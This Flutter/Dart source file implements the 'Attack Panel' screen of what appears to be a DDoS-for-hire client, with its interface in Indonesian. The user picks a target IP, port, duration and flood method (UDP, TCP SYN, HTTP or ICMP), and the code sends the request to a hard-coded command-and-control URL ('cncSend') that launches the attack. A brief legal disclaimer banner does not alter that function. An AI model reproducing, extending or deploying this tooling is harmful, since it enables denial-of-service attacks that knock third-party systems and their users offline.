import 'dart:math' as math;
import 'package:flutter/material.dart';
import 'package:http/http.dart' as http;
import 'dart:convert';
import 'api.dart';
import 'theme/neo.dart';

class AttackPanel extends StatefulWidget {
  final String sessionKey;
  final List<Map<String, dynamic>> listDoos;

  const AttackPanel({
    super.key,
    required this.sessionKey,
    required this.listDoos,
  });

  @override
  State<AttackPanel> createState() => _AttackPanelState();
}

class _AttackPanelState extends State<AttackPanel>
    with SingleTickerProviderStateMixin {
  final targetCtrl = TextEditingController();
  final portCtrl = TextEditingController();
  final String baseUrl = appBaseUrl;

  String selectedDoosId = "";
  double attackDuration = 60;
  bool _isSending = false;

  late AnimationController _radarCtrl;

  @override
  void initState() {
    super.initState();
    if (widget.listDoos.isNotEmpty) {
      selectedDoosId = widget.listDoos[0]['ddos_id'];
    }
    _radarCtrl = AnimationController(vsync: this, duration: const Duration(seconds: 3))
      ..repeat();
  }

  @override
  void dispose() {
    _radarCtrl.dispose();
    targetCtrl.dispose();
    portCtrl.dispose();
    super.dispose();
  }

  Future<void> _sendDoos() async {
    final target = targetCtrl.text.trim();
    final port = portCtrl.text.trim();
    final key = widget.sessionKey;
    final duration = attackDuration.toInt();
    final isIcmp = selectedDoosId.toLowerCase() == 'icmp';

    if (target.isEmpty) {
      _showResult('Input Tidak Valid', 'Target IP tidak boleh kosong.', type: _ResultType.error);
      return;
    }
    if (!isIcmp && (port.isEmpty || int.tryParse(port) == null)) {
      _showResult('Port Tidak Valid', 'Masukkan port yang valid.', type: _ResultType.warning);
      return;
    }

    setState(() => _isSending = true);
    try {
      final uri = Uri.parse(
          'http://lann-china.pteroq.biz.id:2996/cncSend?key=$key&target=$target&ddos=$selectedDoosId'
          '&port=${port.isEmpty ? 0 : port}&duration=$duration');
      final res = await http.get(uri);
      final data = jsonDecode(res.body);

      if (data['cooldown'] == true) {
        _showResult('Cooldown Aktif', 'Tunggu sebentar sebelum mengirim lagi.', type: _ResultType.warning);
      } else if (data['valid'] == false) {
        _showResult('Sesi Tidak Valid', 'Session key tidak valid. Silakan login ulang.', type: _ResultType.error);
      } else if (data['sended'] == false) {
        _showResult('Gagal Terkirim', 'Gagal mengirim serangan. Server mungkin sedang maintenance.', type: _ResultType.error);
      } else {
        _showResult('Berhasil Diluncurkan', 'Serangan berhasil dikirim ke $target.', type: _ResultType.success);
      }
    } catch (_) {
      _showResult('Koneksi Error', 'Terjadi kesalahan. Coba lagi.', type: _ResultType.error);
    } finally {
      if (mounted) setState(() => _isSending = false);
    }
  }

  void _showResult(String title, String message, {required _ResultType type}) {
    final color = switch (type) {
      _ResultType.success => Neo.cyan,
      _ResultType.warning => Neo.orange,
      _ResultType.error => Neo.red,
    };
    final icon = switch (type) {
      _ResultType.success => Icons.check_rounded,
      _ResultType.warning => Icons.warning_amber_rounded,
      _ResultType.error => Icons.close_rounded,
    };

    showGeneralDialog(
      context: context,
      barrierDismissible: true,
      barrierLabel: '',
      barrierColor: Colors.black45,
      transitionDuration: const Duration(milliseconds: 250),
      transitionBuilder: (_, anim, __, child) => ScaleTransition(
        scale: CurvedAnimation(parent: anim, curve: Curves.easeOutBack),
        child: child,
      ),
      pageBuilder: (ctx, _, __) => Dialog(
        backgroundColor: Colors.transparent,
        insetPadding: const EdgeInsets.symmetric(horizontal: 28),
        child: NeoCard(
          color: Neo.white,
          borderColor: color,
          shadowOffset: 8,
          padding: const EdgeInsets.all(28),
          child: Column(mainAxisSize: MainAxisSize.min, children: [
            Container(
              width: 56, height: 56,
              decoration: BoxDecoration(
                shape: BoxShape.circle, color: color,
                border: Border.all(color: Neo.black, width: 3),
              ),
              child: Icon(icon, color: Neo.white, size: 28),
            ),
            const SizedBox(height: 16),
            Text(title.toUpperCase(), style: const TextStyle(
                color: Neo.black, fontSize: 18, fontWeight: FontWeight.w900, letterSpacing: 0.8)),
            const SizedBox(height: 8),
            Text(message, textAlign: TextAlign.center,
                style: const TextStyle(color: Neo.textMuted, fontSize: 13, height: 1.5)),
            const SizedBox(height: 24),
            NeoButton(label: 'OK', color: color, textColor: Neo.white,
                onPressed: () => Navigator.pop(ctx)),
          ]),
        ),
      ),
    );
  }

  @override
  Widget build(BuildContext context) {
    final isIcmp = selectedDoosId.toLowerCase() == 'icmp';

    return Scaffold(
      backgroundColor: Neo.bg,
      appBar: AppBar(
        backgroundColor: Neo.bg,
        surfaceTintColor: Colors.transparent,
        elevation: 0,
        leading: IconButton(
          icon: Container(
            padding: const EdgeInsets.all(6),
            decoration: BoxDecoration(
              color: Neo.white, borderRadius: BorderRadius.circular(10),
              border: Border.all(color: Neo.black, width: 2.5),
              boxShadow: Neo.shadow(offset: 3),
            ),
            child: const Icon(Icons.arrow_back_rounded, color: Neo.black, size: 20),
          ),
          onPressed: () => Navigator.pop(context),
        ),
        title: Row(mainAxisSize: MainAxisSize.min, children: [
          Container(
            width: 10, height: 10,
            decoration: BoxDecoration(
              shape: BoxShape.circle, color: Neo.red,
              border: Border.all(color: Neo.black, width: 2),
            ),
          ),
          const SizedBox(width: 10),
          const Text('ATTACK PANEL', style: TextStyle(
              color: Neo.black, fontSize: 16, fontWeight: FontWeight.w900, letterSpacing: 1.2)),
        ]),
        centerTitle: true,
      ),
      body: SingleChildScrollView(
        physics: const BouncingScrollPhysics(),
        padding: const EdgeInsets.fromLTRB(16, 8, 16, 40),
        child: Column(children: [
          _buildRadarHero(),
          const SizedBox(height: 24),
          _buildTargetCard(isIcmp),
          const SizedBox(height: 14),
          _buildDurationCard(),
          const SizedBox(height: 14),
          _buildMethodCard(),
          const SizedBox(height: 28),
          _buildLaunchButton(),
          const SizedBox(height: 16),
          _buildWarningBanner(),
        ]),
      ),
    );
  }

  Widget _buildRadarHero() {
    return AnimatedBuilder(
      animation: _radarCtrl,
      builder: (_, __) => SizedBox(
        width: 140, height: 140,
        child: CustomPaint(
          painter: _RadarPainter(_radarCtrl.value),
          child: Center(
            child: Container(
              width: 60, height: 60,
              decoration: BoxDecoration(
                shape: BoxShape.circle,
                color: Neo.red,
                border: Border.all(color: Neo.black, width: 3),
                boxShadow: Neo.shadow(offset: 4),
              ),
              child: const Icon(Icons.bolt_rounded, color: Neo.white, size: 28),
            ),
          ),
        ),
      ),
    );
  }

  Widget _buildTargetCard(bool isIcmp) {
    return _SectionCard(
      icon: Icons.gps_fixed_rounded,
      title: 'TARGET',
      subtitle: 'IP address & port tujuan',
      accentColor: Neo.red,
      children: [
        _FieldLabel('Target IP'),
        const SizedBox(height: 6),
        NeoInput(controller: targetCtrl, hint: 'e.g. 192.168.1.1', prefixIcon: Icons.computer_rounded),
        const SizedBox(height: 14),
        _FieldLabel('Port ${isIcmp ? '(ICMP — tidak diperlukan)' : ''}'),
        const SizedBox(height: 6),
        NeoInput(
          controller: portCtrl,
          hint: isIcmp ? 'Dinonaktifkan untuk ICMP' : 'e.g. 80',
          prefixIcon: Icons.settings_ethernet_rounded,
          keyboardType: TextInputType.number,
        ),
      ],
    );
  }

  Widget _buildDurationCard() {
    return _SectionCard(
      icon: Icons.timer_rounded,
      title: 'DURASI SERANGAN',
      subtitle: 'Berapa lama serangan berlangsung',
      accentColor: Neo.orange,
      children: [
        Row(children: [
          Container(
            padding: const EdgeInsets.symmetric(horizontal: 14, vertical: 8),
            decoration: BoxDecoration(
              color: Neo.orange,
              borderRadius: BorderRadius.circular(8),
              border: Border.all(color: Neo.black, width: 2.5),
              boxShadow: Neo.shadow(offset: 3),
            ),
            child: Text('${attackDuration.toInt()} detik', style: const TextStyle(
                color: Neo.white, fontSize: 16, fontWeight: FontWeight.w900)),
          ),
          const SizedBox(width: 12),
          Expanded(
            child: Column(crossAxisAlignment: CrossAxisAlignment.start, children: [
              _DurationBar(value: (attackDuration - 10) / 290),
              const SizedBox(height: 4),
              const Row(
                mainAxisAlignment: MainAxisAlignment.spaceBetween,
                children: [
                  Text('10s', style: TextStyle(color: Neo.textMuted, fontSize: 10)),
                  Text('300s', style: TextStyle(color: Neo.textMuted, fontSize: 10)),
                ],
              ),
            ]),
          ),
        ]),
        const SizedBox(height: 8),
        SliderTheme(
          data: SliderThemeData(
            trackHeight: 4,
            activeTrackColor: Neo.orange,
            inactiveTrackColor: Neo.cream,
            thumbColor: Neo.black,
            thumbShape: const RoundSliderThumbShape(enabledThumbRadius: 10),
            overlayShape: const RoundSliderOverlayShape(overlayRadius: 20),
            overlayColor: Neo.orange.withOpacity(0.15),
          ),
          child: Slider(
            value: attackDuration,
            min: 10,
            max: 300,
            divisions: 29,
            onChanged: (v) => setState(() => attackDuration = v),
          ),
        ),
      ],
    );
  }

  Widget _buildMethodCard() {
    return _SectionCard(
      icon: Icons.flash_on_rounded,
      title: 'METODE SERANGAN',
      subtitle: 'Pilih protokol / vektor DDoS',
      accentColor: Neo.blue,
      children: [
        Container(
          padding: const EdgeInsets.symmetric(horizontal: 14, vertical: 4),
          decoration: BoxDecoration(
            color: Neo.white,
            borderRadius: BorderRadius.circular(10),
            border: Border.all(color: Neo.black, width: 2.5),
          ),
          child: DropdownButtonHideUnderline(
            child: DropdownButton<String>(
              value: selectedDoosId,
              isExpanded: true,
              dropdownColor: Neo.white,
              icon: const Icon(Icons.expand_more_rounded, color: Neo.black, size: 20),
              style: const TextStyle(color: Neo.black, fontSize: 14, fontWeight: FontWeight.w600),
              items: widget.listDoos.map((doos) {
                final id = doos['ddos_id'] as String;
                return DropdownMenuItem<String>(
                  value: id,
                  child: Row(children: [
                    Container(width: 8, height: 8,
                        decoration: BoxDecoration(shape: BoxShape.circle, color: _methodColor(id))),
                    const SizedBox(width: 10),
                    Text(doos['ddos_name'], style: const TextStyle(color: Neo.black)),
                  ]),
                );
              }).toList(),
              onChanged: (v) => setState(() => selectedDoosId = v!),
            ),
          ),
        ),
        const SizedBox(height: 12),
        _MethodChip(id: selectedDoosId),
      ],
    );
  }

  Widget _buildLaunchButton() {
    return NeoButton(
      label: _isSending ? 'MELUNCURKAN...' : 'LUNCURKAN SERANGAN',
      icon: _isSending ? null : Icons.bolt_rounded,
      color: _isSending ? Neo.cream : Neo.red,
      textColor: _isSending ? Neo.textMuted : Neo.white,
      onPressed: _isSending ? null : _sendDoos,
    );
  }

  Widget _buildWarningBanner() {
    return NeoCard(
      color: Neo.red.withOpacity(0.06),
      borderColor: Neo.red,
      padding: const EdgeInsets.all(14),
      child: const Row(
        crossAxisAlignment: CrossAxisAlignment.start,
        children: [
          Icon(Icons.warning_amber_rounded, color: Neo.red, size: 16),
          SizedBox(width: 10),
          Expanded(
            child: Text(
              'Gunakan hanya untuk tujuan yang sah dan dengan izin pemilik sistem. '
              'Penyalahgunaan dapat melanggar hukum.',
              style: TextStyle(color: Neo.textMuted, fontSize: 11, height: 1.5),
            ),
          ),
        ],
      ),
    );
  }
}

Color _methodColor(String id) {
  final lower = id.toLowerCase();
  if (lower.contains('udp')) return Neo.orange;
  if (lower.contains('tcp')) return Neo.blue;
  if (lower.contains('http')) return Neo.cyan;
  if (lower.contains('icmp')) return Neo.purple;
  return Neo.blue;
}

class _MethodChip extends StatelessWidget {
  final String id;
  const _MethodChip({required this.id});

  String get _desc {
    final lower = id.toLowerCase();
    if (lower.contains('udp')) return 'UDP Flood — mengirim banyak paket UDP ke target';
    if (lower.contains('tcp')) return 'TCP SYN Flood — membanjiri koneksi TCP';
    if (lower.contains('http')) return 'HTTP Flood — request masif ke web server';
    if (lower.contains('icmp')) return 'ICMP Ping Flood — tidak memerlukan port';
    return 'Metode serangan terpilih';
  }

  @override
  Widget build(BuildContext context) {
    final color = _methodColor(id);
    return NeoCard(
      color: color.withOpacity(0.06),
      borderColor: color,
      padding: const EdgeInsets.all(12),
      child: Row(children: [
        Icon(Icons.info_outline_rounded, color: color, size: 14),
        const SizedBox(width: 8),
        Expanded(child: Text(_desc,
            style: TextStyle(color: color, fontSize: 11, height: 1.4, fontWeight: FontWeight.w600))),
      ]),
    );
  }
}

class _DurationBar extends StatelessWidget {
  final double value;
  const _DurationBar({required this.value});

  @override
  Widget build(BuildContext context) {
    return ClipRRect(
      borderRadius: BorderRadius.circular(3),
      child: Stack(children: [
        Container(height: 6, color: Neo.cream),
        AnimatedContainer(
          duration: const Duration(milliseconds: 200),
          height: 6,
          width: (MediaQuery.of(context).size.width - 200) * value,
          decoration: BoxDecoration(
            color: Neo.orange,
            borderRadius: BorderRadius.circular(3),
            border: Border.all(color: Neo.black, width: 1.5),
          ),
        ),
      ]),
    );
  }
}

class _SectionCard extends StatelessWidget {
  final IconData icon;
  final String title;
  final String subtitle;
  final Color accentColor;
  final List<Widget> children;

  const _SectionCard({
    required this.icon,
    required this.title,
    required this.subtitle,
    required this.accentColor,
    required this.children,
  });

  @override
  Widget build(BuildContext context) {
    return NeoCard(
      color: Neo.white,
      borderColor: accentColor,
      padding: EdgeInsets.zero,
      child: Column(
        crossAxisAlignment: CrossAxisAlignment.stretch,
        children: [
          Container(
            padding: const EdgeInsets.symmetric(horizontal: 18, vertical: 14),
            decoration: const BoxDecoration(
              border: Border(bottom: BorderSide(color: Neo.black, width: 2.5)),
            ),
            child: Row(children: [
              Container(
                width: 36, height: 36,
                decoration: BoxDecoration(
                  color: accentColor, borderRadius: BorderRadius.circular(8),
                  border: Border.all(color: Neo.black, width: 2),
                ),
                child: Icon(icon, color: Neo.white, size: 17),
              ),
              const SizedBox(width: 12),
              Column(crossAxisAlignment: CrossAxisAlignment.start, children: [
                Text(title, style: const TextStyle(color: Neo.black, fontSize: 14, fontWeight: FontWeight.w900, letterSpacing: 0.8)),
                Text(subtitle, style: const TextStyle(color: Neo.textMuted, fontSize: 11)),
              ]),
            ]),
          ),
          Padding(
            padding: const EdgeInsets.all(18),
            child: Column(
              crossAxisAlignment: CrossAxisAlignment.stretch,
              children: children,
            ),
          ),
        ],
      ),
    );
  }
}

class _FieldLabel extends StatelessWidget {
  final String text;
  const _FieldLabel(this.text);

  @override
  Widget build(BuildContext context) {
    return Text(text, style: const TextStyle(
        color: Neo.black, fontSize: 12, fontWeight: FontWeight.w800, letterSpacing: 0.6));
  }
}

class _RadarPainter extends CustomPainter {
  final double t;
  _RadarPainter(this.t);

  @override
  void paint(Canvas canvas, Size size) {
    final cx = size.width / 2;
    final cy = size.height / 2;
    final maxR = size.width / 2;

    for (int i = 1; i <= 3; i++) {
      final r = maxR * i / 3;
      canvas.drawCircle(
        Offset(cx, cy),
        r,
        Paint()
          ..color = Neo.red.withOpacity(0.15)
          ..style = PaintingStyle.stroke
          ..strokeWidth = 1.5,
      );
    }

    final crossPaint = Paint()
      ..color = Neo.red.withOpacity(0.2)
      ..strokeWidth = 1;
    canvas.drawLine(Offset(cx, cy - maxR), Offset(cx, cy + maxR), crossPaint);
    canvas.drawLine(Offset(cx - maxR, cy), Offset(cx + maxR, cy), crossPaint);

    final sweepAngle = t * math.pi * 2;
    final sweepPaint = Paint()
      ..shader = SweepGradient(
        startAngle: sweepAngle - 1.2,
        endAngle: sweepAngle,
        colors: [Colors.transparent, Neo.red.withOpacity(0.4)],
      ).createShader(Rect.fromCircle(center: Offset(cx, cy), radius: maxR))
      ..style = PaintingStyle.fill;
    canvas.drawArc(
      Rect.fromCircle(center: Offset(cx, cy), radius: maxR),
      sweepAngle - 1.2, 1.2, true, sweepPaint,
    );

    final sweepLine = Paint()
      ..color = Neo.red
      ..strokeWidth = 2;
    canvas.drawLine(
      Offset(cx, cy),
      Offset(cx + math.cos(sweepAngle) * maxR, cy + math.sin(sweepAngle) * maxR),
      sweepLine,
    );

    final rand = math.Random(42);
    for (int i = 0; i < 4; i++) {
      final angle = rand.nextDouble() * math.pi * 2;
      final dist = rand.nextDouble() * maxR * 0.8 + maxR * 0.1;
      final blipX = cx + math.cos(angle) * dist;
      final blipY = cy + math.sin(angle) * dist;
      final diff = (sweepAngle - angle) % (math.pi * 2);
      final opacity = math.max(0.0, 1.0 - diff / (math.pi * 2));

      if (opacity > 0.05) {
        canvas.drawCircle(
          Offset(blipX, blipY), 3,
          Paint()..color = Neo.red.withOpacity(opacity * 0.9),
        );
        canvas.drawCircle(
          Offset(blipX, blipY), 6,
          Paint()
            ..color = Neo.red.withOpacity(opacity * 0.3)
            ..style = PaintingStyle.stroke
            ..strokeWidth = 1.5,
        );
      }
    }
  }

  @override
  bool shouldRepaint(_RadarPainter old) => old.t != t;
}

enum _ResultType { success, warning, error }
